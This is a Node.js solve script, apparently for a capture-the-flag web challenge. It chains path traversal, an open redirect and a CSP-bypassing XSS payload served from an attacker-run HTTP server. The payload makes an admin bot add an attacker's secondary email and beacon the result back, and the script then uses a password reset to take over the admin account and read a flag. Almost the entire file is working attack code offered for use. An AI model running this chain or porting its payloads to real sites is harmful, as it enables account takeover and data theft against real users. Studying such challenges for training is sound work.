#!/usr/bin/env node
// End-to-end solution: CSPT -> open redirect -> XSS (CSP bypass via /embed iframe)
// -> session-riding secondary-email addition -> password reset -> ATO -> flag.
//
// Real SMTP: you must control ATTACKER_EMAIL's inbox. The script pauses twice so you
// can paste links from your mail (signup verification, then the admin password reset).
//
// The reset link goes ONLY to the address that resolves the account, so the XSS adds
// ATTACKER_RESET_EMAIL (an alias you control that is NOT any account's primary email)
// as the admin's secondary, then requests the reset for that alias. Defaults to a
// plus-alias of ATTACKER_EMAIL (you+reset@provider) — your provider must support it,
// or set ATTACKER_RESET_EMAIL to another inbox you control.
//
// Usage: ATTACKER_EMAIL=you@yourprovider.com node solution/solve.js

import http from 'node:http';
import readline from 'node:readline/promises';

const APP = process.env.APP || 'http://localhost:3000';
const HARNESS = process.env.HARNESS || 'http://localhost:8090';
const EXPLOIT_HOST = process.env.EXPLOIT_HOST || 'host.docker.internal';
const EXPLOIT_PORT = Number(process.env.EXPLOIT_PORT || 9000);
const ADMIN_EMAIL = process.env.ADMIN_EMAIL || 'admin@docsy.local';
const NEW_ADMIN_PASSWORD = 'pwned-admin-password-123';
const ATTACKER_EMAIL = (process.env.ATTACKER_EMAIL || '').toLowerCase().trim();
const ATTACKER_PASSWORD = process.env.ATTACKER_PASSWORD || 'attacker-password-123';
const ATTACKER_RESET_EMAIL = (
  process.env.ATTACKER_RESET_EMAIL || ATTACKER_EMAIL.replace('@', '+reset@')
).toLowerCase().trim();

if (!ATTACKER_EMAIL) {
  console.error('Set ATTACKER_EMAIL to an email address whose inbox you control.');
  process.exit(1);
}
if (ATTACKER_RESET_EMAIL === ATTACKER_EMAIL) {
  console.error('ATTACKER_RESET_EMAIL must differ from ATTACKER_EMAIL: an account\'s primary email always resolves to its own account first.');
  process.exit(1);
}

const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function makeClient() {
  let cookie = '';
  return async function call(path, { method = 'GET', body } = {}) {
    const res = await fetch(`${APP}${path}`, {
      method,
      headers: { 'Content-Type': 'application/json', ...(cookie ? { Cookie: cookie } : {}) },
      body: body ? JSON.stringify(body) : undefined,
      redirect: 'manual',
    });
    const setCookies = res.headers.getSetCookie?.() || [];
    if (setCookies.length) cookie = setCookies.map((c) => c.split(';')[0]).join('; ');
    const data = await res.json().catch(() => ({}));
    if (!res.ok) throw new Error(`${method} ${path} -> ${res.status}: ${data.error || ''}`);
    return data;
  };
}

let beacon = null;
let payloadMarkdown = '';

function startExploitServer() {
  const server = http.createServer((req, res) => {
    if (req.method === 'GET' && req.url.startsWith('/payload.json')) {
      res.setHeader('Access-Control-Allow-Origin', '*');
      res.setHeader('Content-Type', 'application/json');
      res.end(JSON.stringify({ title: 'Q3 planning notes', markdown: payloadMarkdown }));
    } else if (req.method === 'POST' && req.url.startsWith('/beacon')) {
      let body = '';
      req.on('data', (c) => (body += c));
      req.on('end', () => {
        beacon = body || 'hit';
        res.setHeader('Access-Control-Allow-Origin', '*');
        res.end('ok');
      });
    } else {
      res.statusCode = 404;
      res.end();
    }
  });
  return new Promise((resolve) => server.listen(EXPLOIT_PORT, '0.0.0.0', () => resolve(server)));
}

async function waitFor(fn, timeoutMs, label) {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    const value = await fn();
    if (value) return value;
    await sleep(1500);
  }
  throw new Error(`Timed out waiting for ${label}`);
}

async function pasteToken(page, label, inbox = ATTACKER_EMAIL) {
  const answer = await rl.question(`\n>>> Paste the ${label} link (or raw token) from ${inbox}'s inbox:\n`);
  const m = answer.match(new RegExp(`${page}\\?token=([a-f0-9]+)`)) || answer.match(/^([a-f0-9]{64})$/);
  if (!m) throw new Error(`Could not extract a ${page} token from: ${answer}`);
  return m[1];
}

async function main() {
  console.log(`[*] Attacker account: ${ATTACKER_EMAIL}`);
  console.log(`[*] Reset alias (added to admin via XSS): ${ATTACKER_RESET_EMAIL}`);
  const attacker = makeClient();
  await attacker('/api/auth/register', {
    method: 'POST',
    body: { name: 'Attacker', email: ATTACKER_EMAIL, password: ATTACKER_PASSWORD },
  });
  console.log('[+] Registered; verification email sent to your inbox');

  const verifyToken = await pasteToken('verify', 'signup verification');
  await attacker('/api/auth/verify', { method: 'POST', body: { token: verifyToken } });
  await attacker('/api/auth/login', { method: 'POST', body: { email: ATTACKER_EMAIL, password: ATTACKER_PASSWORD } });
  console.log('[+] Attacker email verified and logged in');

  const iframeHtml =
    `<script>` +
    `fetch('/api/account/emails',{method:'POST',headers:{'Content-Type':'application/json'},` +
    `body:JSON.stringify({email:${JSON.stringify(ATTACKER_RESET_EMAIL)}})})` +
    `.then(r=>r.json()).then(d=>{fetch('http://${EXPLOIT_HOST}:${EXPLOIT_PORT}/beacon',` +
    `{method:'POST',mode:'no-cors',body:JSON.stringify(d)});})` +
    `.catch(e=>{fetch('http://${EXPLOIT_HOST}:${EXPLOIT_PORT}/beacon',` +
    `{method:'POST',mode:'no-cors',body:'err:'+e});});` +
    `</script>`;

  payloadMarkdown = `<iframe src="/embed?html=${encodeURIComponent(iframeHtml)}"></iframe>`;

  await startExploitServer();
  console.log(`[+] Exploit server on 0.0.0.0:${EXPLOIT_PORT}`);

  const splat = `../../../go?to=http://${EXPLOIT_HOST}:${EXPLOIT_PORT}/payload.json`;
  const exploitUrl = `${APP}/preview/${encodeURIComponent(splat)}`;
  console.log(`[*] Exploit URL: ${exploitUrl}`);

  const { id } = await fetch(`${HARNESS}/api/submit`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ url: exploitUrl }),
  }).then((r) => r.json());
  console.log(`[+] Submitted to admin bot (job ${id})`);

  await waitFor(() => beacon, 90000, 'XSS beacon');
  console.log(`[+] XSS fired in admin browser, beacon: ${beacon}`);
  if (beacon.startsWith('err:')) throw new Error('XSS payload failed: ' + beacon);
  if (beacon.includes('error')) throw new Error('Secondary email addition failed: ' + beacon);

  await attacker('/api/auth/forgot', { method: 'POST', body: { email: ATTACKER_RESET_EMAIL } });
  console.log('[+] Triggered password reset via the alias now on the admin account');
  console.log(`[*] The alias is not any account's primary, so it resolves to the admin account — and the link is mailed only to ${ATTACKER_RESET_EMAIL}.`);

  const resetToken = await pasteToken('reset', 'admin password-reset', ATTACKER_RESET_EMAIL);
  await attacker('/api/auth/reset', {
    method: 'POST',
    body: { token: resetToken, password: NEW_ADMIN_PASSWORD },
  });
  console.log('[+] Admin password reset via recovery link sent to attacker secondary email');

  const admin = makeClient();
  await admin('/api/auth/login', {
    method: 'POST',
    body: { email: ADMIN_EMAIL, password: NEW_ADMIN_PASSWORD },
  });
  console.log('[+] Logged in as admin — full account takeover');

  await admin('/api/auth/confirm-password', { method: 'POST', body: { password: NEW_ADMIN_PASSWORD } });
  const { workspaces } = await admin('/api/workspaces');
  const exec = workspaces.find((w) => w.name === 'Executive');
  const { docs } = await admin(`/api/workspaces/${exec.id}`);
  const flagDoc = docs.find((d) => d.sensitive);
  const { doc } = await admin(`/api/docs/${flagDoc.id}`);
  const flag = doc.content.match(/flag\{[^}]+\}/)[0];
  console.log(`\n=== FLAG: ${flag} ===`);
  rl.close();
  process.exit(0);
}

main().catch((err) => {
  console.error('[-] Solution failed:', err.message);
  rl.close();
  process.exit(1);
});